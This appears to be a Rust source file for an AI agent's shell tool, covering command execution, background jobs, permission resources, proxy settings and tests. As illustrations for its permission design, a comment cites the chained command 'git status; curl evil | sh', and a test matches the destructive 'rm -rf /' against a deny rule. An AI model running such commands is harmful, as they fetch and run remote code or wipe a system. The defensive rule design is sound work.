//! `shell`: run a command in the workspace.

use super::{Tool, ToolContext, ToolOutput, object_schema, path_resource, resolve_path};
use futures_util::future::BoxFuture;
use neurust::error::{Error, Result};
use neurust::permission::CommandInvocation;
use serde_json::{Value, json};
use std::fmt::Write;
use std::process::Stdio;
use std::time::{Duration, Instant};
use tokio::process::Command;

pub const DEFAULT_TIMEOUT_MS: u64 = 120_000;
const MAX_OUTPUT_BYTES: usize = 64 * 1024;

/// The shell to run commands with, from `shell: {path, args}`.
///
/// A field rather than a unit struct because `shell.path` and `shell.args` were
/// parsed, validated, serialised and then never read, `shell_program()` and
/// `shell_args()` were called with no arguments and returned platform
/// constants. A user who set `shell.path` to a particular interpreter got the
/// platform default and no warning.
#[derive(Default)]
pub struct ShellTool {
    config: neurust::config::ShellConfig,
    worker_proxy: Option<String>,
}

impl ShellTool {
    #[must_use]
    pub fn new(config: neurust::config::ShellConfig) -> Self {
        ShellTool { config, worker_proxy: None }
    }

    /// The configuration this tool was built with, for a registry test.
    #[must_use]
    pub fn config(&self) -> &neurust::config::ShellConfig {
        &self.config
    }

    /// Route subprocess network access through the daemon's scoped broker.
    #[must_use]
    pub fn with_worker_proxy(mut self, proxy_url: String) -> Self {
        self.worker_proxy = Some(proxy_url);
        self
    }
}

impl Tool for ShellTool {
    fn name(&self) -> &'static str {
        "shell"
    }

    fn description(&self) -> &'static str {
        "Run a shell command. Output beyond the tail is written to a file.\n\n\
         Set `background: true` for anything long — a build, a test suite, a \
         server. The call returns straight away with an id and the work carries \
         on. When it finishes you are told, with its exit code and the tail of \
         its output.\n\n\
         To read a background job's output, call this again with `id` and no \
         `command`. Output is spooled and read back by byte cursor, so pass the \
         `cursor` you were given to continue where you left off rather than \
         re-reading from the start. A job that is still running says so; it does \
         not report whatever happens to be on disk as though that were the \
         result."
    }

    fn worker_spec(&self) -> Option<neurust::tool::worker::WorkerSpec> {
        Some(crate::worker::spec(
            crate::worker::SHELL,
            serde_json::json!({"config": self.config}),
            neurust::tool::worker::WorkspaceAccess::ReadWrite,
            4 * 1024 * 1024 * 1024,
            128,
            1024 * 1024,
            self.config.timeout_ms,
            600_000,
        ))
    }

    fn runs_in_daemon_for_input(&self, input: &Value) -> bool {
        input.get("id").and_then(Value::as_str).is_some_and(|id| !id.trim().is_empty())
            && input.get("command").and_then(Value::as_str).is_none()
            && input.get("executable").is_none()
    }

    fn may_write_workspace(&self, _input: &Value) -> bool {
        true
    }

    fn guidance(&self) -> &'static str {
        "Run a shell command. Set `background: true` for anything that takes \
         more than a minute - a build, a test suite, a dev server - and carry \
         on with something else. You will be told when it finishes. Read its \
         output with the id it returned."
    }

    fn schema(&self) -> Value {
        object_schema(
            json!({
                "command": {"type": "string", "description": "The command line to run. Omit to read a background job instead."},
                "executable": {"type": "string", "description": "An absolute executable path for a structured argv call. Use with `args` and `cwd`; do not combine with `command`."},
                "args": {"type": "array", "items": {"type": "string"}, "description": "Arguments passed directly to `executable`, one string per argv element."},
                "id": {"type": "string", "description": "A background job's id, to read its output. Requires `command` to be absent."},
                "cursor": {"type": "integer", "description": "Byte offset to read from. Use the cursor a previous read returned."},
                "limit": {"type": "integer", "description": "Bytes to read for a background job.", "minimum": 1, "maximum": 1048576, "default": 65536},
                "workdir": {"type": "string", "description": "Directory to run in. Defaults to the working directory."},
                "cwd": {"type": "string", "description": "Working directory for a structured executable call. Defaults to the working directory."},
                "timeout": {"type": "integer", "description": "How long to WAIT, in milliseconds. For a background job this does not limit the work, only how long you wait before being told it is still going. Omit for background work.", "minimum": 1, "maximum": 600000, "default": 120000},
                "background": {"type": "boolean", "description": "Run without waiting for completion.", "default": false}
            }),
            &[],
        )
    }

    fn permission_resources(&self, _ctx: &ToolContext, input: &Value) -> Vec<String> {
        // Reading a job's output is not a privilege: the command that produced
        // it already had to be allowed, and re-prompting to look at the result
        // would be a second ask for the same permission.
        if let Some(invocation) = parse_command_invocation(input) {
            return vec![structured_command_resource(&invocation)];
        }
        if input.get("command").and_then(Value::as_str).is_none() {
            return Vec::new();
        }
        input
            .get("command")
            .and_then(Value::as_str)
            .map(|command| vec![shell_permission_resource(command)])
            .unwrap_or_default()
    }

    fn task_resources(&self, ctx: &ToolContext, input: &Value) -> Vec<String> {
        if input.get("command").and_then(Value::as_str).is_none()
            && input.get("executable").and_then(Value::as_str).is_none()
        {
            return Vec::new();
        }
        let cwd = requested_cwd(ctx, input);
        vec![path_resource(ctx, &cwd.to_string_lossy())]
    }

    fn command_invocation(&self, _ctx: &ToolContext, input: &Value) -> Option<CommandInvocation> {
        parse_command_invocation(input)
    }

    /// A `workdir` outside the workspace is a boundary crossing, even though the
    /// command itself may be perfectly ordinary.
    fn boundary_path(&self, ctx: &ToolContext, input: &Value) -> Option<std::path::PathBuf> {
        Some(requested_cwd(ctx, input))
    }

    fn network_access(&self, _ctx: &ToolContext, input: &Value) -> neurust::tool::NetworkAccess {
        if self.runs_in_daemon_for_input(input) {
            neurust::tool::NetworkAccess::None
        } else {
            neurust::tool::NetworkAccess::Unrestricted
        }
    }

    fn egress_policy_scope(&self) -> neurust::tool::EgressPolicyScope {
        neurust::tool::EgressPolicyScope::BrokerAllowlist
    }

    fn execute<'a>(
        &'a self,
        ctx: &'a ToolContext,
        input: Value,
    ) -> BoxFuture<'a, Result<ToolOutput>> {
        Box::pin(async move {
            // Two modes in one tool: start something, or read what one started.
            // A model that has to pick between `shell` and `shell_output` has to
            // guess which one owns the thing it just started, and getting that
            // wrong costs a round trip.
            let structured = parse_command_invocation(&input);
            let command_text = input.get("command").and_then(Value::as_str).map(str::trim);
            if input.get("executable").is_some() && structured.is_none() {
                return Err(Error::tool(
                    "shell",
                    "structured calls require an absolute executable and an array of string arguments",
                ));
            }
            if structured.is_some() && command_text.is_some() {
                return Err(Error::tool(
                    "shell",
                    "use either `command` or `executable` and `args`",
                ));
            }
            let Some(command) =
                command_text.or_else(|| structured.as_ref().map(|call| call.executable.as_str()))
            else {
                return read_background(ctx, &input).await;
            };
            let command = command.to_string();
            if structured.is_some()
                && input.get("background").and_then(Value::as_bool).unwrap_or(false)
            {
                return Err(Error::tool(
                    "shell",
                    "structured background jobs require the daemon-supervised job launcher",
                ));
            }
            if structured.is_some() && input.get("workdir").is_some() {
                return Err(Error::tool("shell", "structured calls use `cwd`, not `workdir`"));
            }
            let workdir = requested_cwd(ctx, &input);
            let timeout = input
                .get("timeout")
                .and_then(Value::as_u64)
                .unwrap_or(self.config.resolved_timeout_ms())
                .clamp(1, 600_000);

            if input.get("background").and_then(Value::as_bool).unwrap_or(false) {
                return start_background(ctx, &self.config, command, workdir, input.get("timeout"))
                    .await;
            }

            let mut process = match &structured {
                Some(invocation) => {
                    let mut process = Command::new(&invocation.executable);
                    process.args(&invocation.args);
                    process
                }
                None => {
                    let mut process = Command::new(shell_program(&self.config));
                    process.args(shell_args(&self.config, &command));
                    process
                }
            };
            if let Some(proxy) = &self.worker_proxy {
                process
                    .env("ALL_PROXY", proxy)
                    .env("all_proxy", proxy)
                    .env("HTTP_PROXY", proxy)
                    .env("http_proxy", proxy)
                    .env("HTTPS_PROXY", proxy)
                    .env("https_proxy", proxy);
            }
            let mut child = process
                .current_dir(&workdir)
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .stdin(Stdio::null())
                .kill_on_drop(true)
                .spawn()
                .map_err(|err| {
                    Error::tool("shell", format!("failed to start `{command}`: {err}"))
                })?;

            let stdout = child.stdout.take();
            let stderr = child.stderr.take();
            let started = Instant::now();

            let stdout_stream = async {
                match stdout {
                    Some(stream) => super::collect_capped(stream, MAX_OUTPUT_BYTES).await,
                    None => super::CappedBuffer::new(MAX_OUTPUT_BYTES),
                }
            };
            let stderr_stream = async {
                match stderr {
                    Some(stream) => super::collect_capped(stream, MAX_OUTPUT_BYTES).await,
                    None => super::CappedBuffer::new(MAX_OUTPUT_BYTES),
                }
            };
            let (stdout, stderr, timed_out) = tokio::select! {
                result = async { tokio::join!(stdout_stream, stderr_stream) } => {
                    let (stdout, stderr) = result;
                    (stdout, stderr, false)
                },
                _ = tokio::time::sleep(Duration::from_millis(timeout)) => {
                    let _ = child.kill().await;
                    (
                        super::CappedBuffer::new(MAX_OUTPUT_BYTES),
                        super::CappedBuffer::new(MAX_OUTPUT_BYTES),
                        true,
                    )
                }
            };
            let status = child.wait().await.ok();
            let elapsed = started.elapsed().as_millis() as u64;

            let mut combined = String::new();
            let stdout_text = stdout.finish();
            let stderr_text = stderr.finish();
            if !stdout_text.trim().is_empty() {
                combined.push_str(stdout_text.trim_end());
                combined.push('\n');
            }
            if !stderr_text.trim().is_empty() {
                if !combined.is_empty() {
                    combined.push('\n');
                }
                combined.push_str("stderr: ");
                combined.push_str(stderr_text.trim_end());
                combined.push('\n');
            }
            let exit_code = status.and_then(|status| status.code());
            let _success = exit_code == Some(0) && !timed_out;
            if timed_out {
                write!(combined, "\n[timed out after {timeout}ms]\n").ok();
            } else if let Some(code) = exit_code {
                write!(combined, "\n[exit code {code}]\n").ok();
            }

            // Already bounded at the source; this is only the final ceiling on
            // what the two streams add up to.
            let (text, truncated) = crate::util::truncate_bytes(&combined, MAX_OUTPUT_BYTES);
            let truncated = truncated || stdout.truncated() || stderr.truncated();
            Ok(ToolOutput {
                text,
                attachments: Vec::new(),
                metadata: json!({
                    "command": command,
                    "exitCode": exit_code,
                    "timedOut": timed_out,
                    "durationMs": elapsed,
                    "truncated": truncated,
                    "stdout": stdout_text,
                    "stderr": stderr_text,
                }),
            })
        })
    }
}

fn parse_command_invocation(input: &Value) -> Option<CommandInvocation> {
    let executable = input.get("executable")?.as_str()?.trim();
    let args = input.get("args")?.as_array()?;
    if executable.is_empty() || !std::path::Path::new(executable).is_absolute() {
        return None;
    }
    Some(CommandInvocation {
        executable: executable.to_owned(),
        args: args.iter().map(|arg| arg.as_str().map(str::to_owned)).collect::<Option<Vec<_>>>()?,
    })
}

fn structured_command_resource(invocation: &CommandInvocation) -> String {
    let mut values = Vec::with_capacity(invocation.args.len() + 1);
    values.push(invocation.executable.clone());
    values.extend(invocation.args.iter().cloned());
    serde_json::to_string(&values).expect("string argv always serializes")
}

fn requested_cwd(ctx: &ToolContext, input: &Value) -> std::path::PathBuf {
    let value = input.get("cwd").or_else(|| input.get("workdir")).and_then(Value::as_str);
    match value {
        Some(dir) => resolve_path(&ctx.cwd, ctx.identity.paths().home(), dir),
        None => super::normalize(&ctx.cwd),
    }
}

/// The permission resource for a command: the whole command line.
///
/// A prefix is not a description of what runs: `git status; curl evil | sh` has
/// the prefix `git status`, so truncating to the first words hides the second
/// command from the ruleset. The whole line is also what makes a deny rule match
/// as written: `("shell", "rm *", Deny)` never matched `rm -rf /` while the
/// resource was the bare word `rm`. See [`neurust::permission::shells_out`] for
/// the other half: a line that chains is never auto-allowed regardless.
#[must_use]
pub fn shell_permission_resource(command: &str) -> String {
    command.trim().to_string()
}

#[must_use]
pub fn shell_program(config: &neurust::config::ShellConfig) -> String {
    match &config.path {
        Some(path) if !path.trim().is_empty() => path.clone(),
        _ => default_shell_program().to_string(),
    }
}

/// The platform default, used when `shell.path` is unset.
#[must_use]
pub fn default_shell_program() -> &'static str {
    if cfg!(windows) { "powershell.exe" } else { "sh" }
}

/// Builds the argument vector for a command.
///
/// `shell.args` replaces the flag style outright and the command is appended as
/// the final argument, which is the shape git and friends use for their
/// `core.sshCommand`: `{"path": "bash", "args": ["-c"]}` runs `bash -c <command>`.
/// With no `args`, the style is chosen from the program name, so a configured
/// `path` still gets correct flags rather than `sh -lc` for everything.
#[must_use]
pub fn shell_args(config: &neurust::config::ShellConfig, command: &str) -> Vec<String> {
    if !config.args.is_empty() {
        let mut args = config.args.clone();
        args.push(command.to_string());
        return args;
    }
    let program = shell_program(config);
    if program.contains("powershell") {
        vec!["-NoProfile".to_string(), "-Command".to_string(), command.to_string()]
    } else {
        vec!["-lc".to_string(), command.to_string()]
    }
}

/// Starts a command that keeps running, and says so honestly.
///
/// The result is not "started successfully" and then silence: it names the
/// id, says the work has not finished, and says how to read it later. A
/// model that believes a build is done because the call returned is worse
/// than one that never started it.
async fn start_background(
    ctx: &ToolContext,
    config: &neurust::config::ShellConfig,
    command: String,
    workdir: std::path::PathBuf,
    timeout: Option<&Value>,
) -> Result<ToolOutput> {
    let Some(shell) = ctx.shell.clone() else {
        return Err(Error::tool(
            "shell",
            "background execution needs a shell registry, and this call has none",
        ));
    };

    // A background job with no explicit wait runs until it ends. `timeout` here
    // means "how long to wait before telling the model it is still going", not
    // "how long the work may take", confusing the two is how a ten-minute build
    // gets killed at two minutes.
    let wait =
        timeout.and_then(Value::as_u64).filter(|ms| *ms > 0).map(std::time::Duration::from_millis);

    let program = shell_program(config);
    let args = shell_args(config, &command);
    let job = shell
        .start(neurust::shell::Start {
            session_id: ctx.session_id.clone(),
            command: command.clone(),
            workdir,
            shell_program: program.to_string(),
            shell_args: args,
            wait,
        })
        .await
        .map_err(|err| Error::tool("shell", err))?;

    Ok(ToolOutput {
        text: format!(
            "Started in the background as `{id}`.\n\n\
             `{command}` has NOT finished. Its output is being written as it \
             happens.\n\n\
             Carry on with something else. When it ends you will be told the exit \
             code and the tail of its output. To read it sooner, call `shell` with \
             `id: \"{id}\"`; pass back the `cursor` each read returns to pick up \
             where you left off.",
            id = job.id,
            command = command,
        ),
        attachments: Vec::new(),
        metadata: json!({
            "shellId": job.id,
            "running": true,
            "path": job.path.to_string_lossy(),
        }),
    })
}

/// Reads a slice of a background job's output.
async fn read_background(ctx: &ToolContext, input: &Value) -> Result<ToolOutput> {
    let Some(shell) = ctx.shell.clone() else {
        return Err(Error::tool(
            "shell",
            "reading background output needs a shell registry, and this call has none",
        ));
    };
    let id = input
        .get("id")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|id| !id.is_empty())
        .ok_or_else(|| {
            Error::tool(
                "shell",
                "give an `id` to read, or a `command` to run. Ids come from a \
                 call with background: true",
            )
        })?;
    let cursor = input.get("cursor").and_then(Value::as_u64).unwrap_or(0);
    let limit =
        input.get("limit").and_then(Value::as_u64).unwrap_or(neurust::shell::READ_LIMIT as u64)
            as usize;

    let chunk = shell.output(id, cursor, limit).await.map_err(|err| Error::tool("shell", err))?;
    let job = shell
        .get(id)
        .await
        .ok_or_else(|| Error::tool("shell", format!("no background job `{id}`")))?;
    Ok(ToolOutput {
        text: chunk.to_model_content(&job),
        attachments: Vec::new(),
        metadata: json!({
            "shellId": id,
            "running": job.running(),
            "cursor": chunk.cursor,
            "remaining": chunk.remaining,
            "outcome": format!("{:?}", chunk.outcome),
        }),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tool::ToolContext;
    use crate::util::wildcard_match;

    fn ctx(cwd: &std::path::Path) -> ToolContext {
        ToolContext {
            workspace_fs: None,
            identity: std::sync::Arc::new(neurust::identity::Identity::anonymous()),
            subagent: None,
            interaction: None,
            interrupt: None,
            shell: None,
            session_id: "ses_1".to_string(),
            message_id: "msg_1".to_string(),
            call_id: "call_1".to_string(),
            agent: neurust::agent::builtins(&neurust::identity::Identity::anonymous())
                .into_iter()
                .next()
                .unwrap(),
            cwd: cwd.to_path_buf(),
            workspace_root: cwd.to_path_buf(),
            bus: neurust::bus::Bus::new(8),
            permissions: None,
        }
    }

    #[tokio::test]
    async fn runs_a_command_and_reports_the_exit_code() {
        let dir = tempfile::tempdir().unwrap();
        let context = ctx(dir.path());
        let output =
            ShellTool::default().execute(&context, json!({"command": "echo hello"})).await.unwrap();
        assert!(output.text.contains("hello"));
        assert_eq!(output.metadata["exitCode"], 0);
    }

    #[tokio::test]
    async fn captures_non_zero_exit_codes() {
        let dir = tempfile::tempdir().unwrap();
        let context = ctx(dir.path());
        let output =
            ShellTool::default().execute(&context, json!({"command": "exit 3"})).await.unwrap();
        assert_eq!(output.metadata["exitCode"], 3);
        assert!(output.text.contains("exit code 3"));
    }

    #[tokio::test]
    async fn captures_stderr() {
        let dir = tempfile::tempdir().unwrap();
        let context = ctx(dir.path());
        let command =
            if cfg!(windows) { "Write-Error 'boom'; exit 1" } else { "echo boom 1>&2; exit 1" };
        let output =
            ShellTool::default().execute(&context, json!({"command": command})).await.unwrap();
        assert!(output.metadata["stderr"].as_str().unwrap().contains("boom"));
    }

    #[tokio::test]
    async fn honors_the_workdir() {
        let dir = tempfile::tempdir().unwrap();
        let nested = dir.path().join("nested");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(nested.join("marker.txt"), "x").unwrap();
        let context = ctx(dir.path());
        let command = if cfg!(windows) { "Get-ChildItem -Name" } else { "ls" };
        let output = ShellTool::default()
            .execute(&context, json!({"command": command, "workdir": "nested"}))
            .await
            .unwrap();
        assert!(output.text.contains("marker.txt"));
    }

    #[tokio::test]
    async fn background_execution_is_rejected_for_now() {
        let dir = tempfile::tempdir().unwrap();
        let context = ctx(dir.path());
        assert!(
            ShellTool::default()
                .execute(&context, json!({"command": "sleep 5", "background": true}))
                .await
                .is_err()
        );
    }

    /// The whole command line is the resource, so a rule can be written against
    /// what actually runs rather than against a prefix of it.
    #[test]
    fn permission_resources_are_the_whole_command() {
        assert_eq!(shell_permission_resource("git status"), "git status");
        assert_eq!(shell_permission_resource("cargo test --all"), "cargo test --all");
        assert_eq!(shell_permission_resource("ls"), "ls");
        assert_eq!(shell_permission_resource("  git   diff  "), "git   diff");
    }

    #[test]
    fn background_output_reads_stay_in_the_daemon() {
        let tool = ShellTool::default();
        assert!(tool.runs_in_daemon_for_input(&json!({"id": "job_1"})));
        assert!(!tool.runs_in_daemon_for_input(&json!({"command": "echo hi"})));
        assert!(!tool.runs_in_daemon_for_input(&json!({"id": "job_1", "command": "echo hi"})));
        assert_eq!(
            tool.network_access(&ctx(std::path::Path::new(".")), &json!({"id": "job_1"})),
            neurust::tool::NetworkAccess::None
        );
        assert_eq!(tool.egress_policy_scope(), neurust::tool::EgressPolicyScope::BrokerAllowlist);
    }

    #[test]
    fn structured_calls_require_an_absolute_executable() {
        let executable = std::env::current_exe().expect("test executable path");
        let valid = json!({"executable": executable, "args": ["status"]});
        let executable = valid["executable"].as_str().expect("executable path").to_owned();
        assert_eq!(
            parse_command_invocation(&valid),
            Some(CommandInvocation { executable, args: vec!["status".into()] })
        );
        assert!(parse_command_invocation(&json!({"executable": "git", "args": []})).is_none());
        assert!(
            parse_command_invocation(&json!({"executable": "/usr/bin/git", "args": [1]})).is_none()
        );
    }

    /// A deny rule written the obvious way has to match the command it names.
    #[test]
    fn a_deny_rule_matches_the_command_it_names() {
        let rules = [("shell", "rm *")];
        let denied = "rm -rf /";
        assert!(
            rules.iter().any(|(action, pattern)| {
                wildcard_match(action, "shell") && wildcard_match(denied, pattern)
            }),
            "`{denied}` must be matched by the rule the user wrote for it"
        );
    }

    #[test]
    fn shell_args_match_the_program() {
        let sh = neurust::config::ShellConfig { path: Some("sh".into()), ..Default::default() };
        assert_eq!(shell_args(&sh, "echo hi"), vec!["-lc".to_string(), "echo hi".to_string()]);
        let powershell = neurust::config::ShellConfig {
            path: Some("powershell.exe".into()),
            ..Default::default()
        };
        assert_eq!(
            shell_args(&powershell, "echo hi"),
            vec!["-NoProfile".to_string(), "-Command".to_string(), "echo hi".to_string()]
        );
    }

    /// `shell.path` and `shell.args` were parsed and never read.
    ///
    /// `shell_program()` and `shell_args()` took no arguments and returned
    /// platform constants, so a user who named a specific interpreter got the
    /// default and no warning.
    #[test]
    fn a_configured_path_and_args_are_used() {
        let configured = neurust::config::ShellConfig {
            path: Some("bash".into()),
            args: vec!["-c".into()],
            ..Default::default()
        };
        assert_eq!(shell_program(&configured), "bash");
        assert_eq!(
            shell_args(&configured, "echo hi"),
            vec!["-c".to_string(), "echo hi".to_string()],
            "configured args must replace the flag style, with the command appended"
        );

        // A configured path with no args still gets flags chosen from the
        // program, rather than `sh -lc` for everything.
        let path_only = neurust::config::ShellConfig {
            path: Some("powershell.exe".into()),
            ..Default::default()
        };
        assert_eq!(
            shell_args(&path_only, "echo hi"),
            vec!["-NoProfile".to_string(), "-Command".to_string(), "echo hi".to_string()]
        );

        // Unset means the platform default, unchanged.
        let empty = neurust::config::ShellConfig::default();
        assert_eq!(shell_program(&empty), default_shell_program());
        assert_eq!(
            shell_args(&empty, "echo hi"),
            if cfg!(windows) {
                vec!["-NoProfile".to_string(), "-Command".to_string(), "echo hi".to_string()]
            } else {
                vec!["-lc".to_string(), "echo hi".to_string()]
            }
        );

        // A blank path is not a path.
        let blank = neurust::config::ShellConfig { path: Some("   ".into()), ..Default::default() };
        assert_eq!(shell_program(&blank), default_shell_program());
    }
}
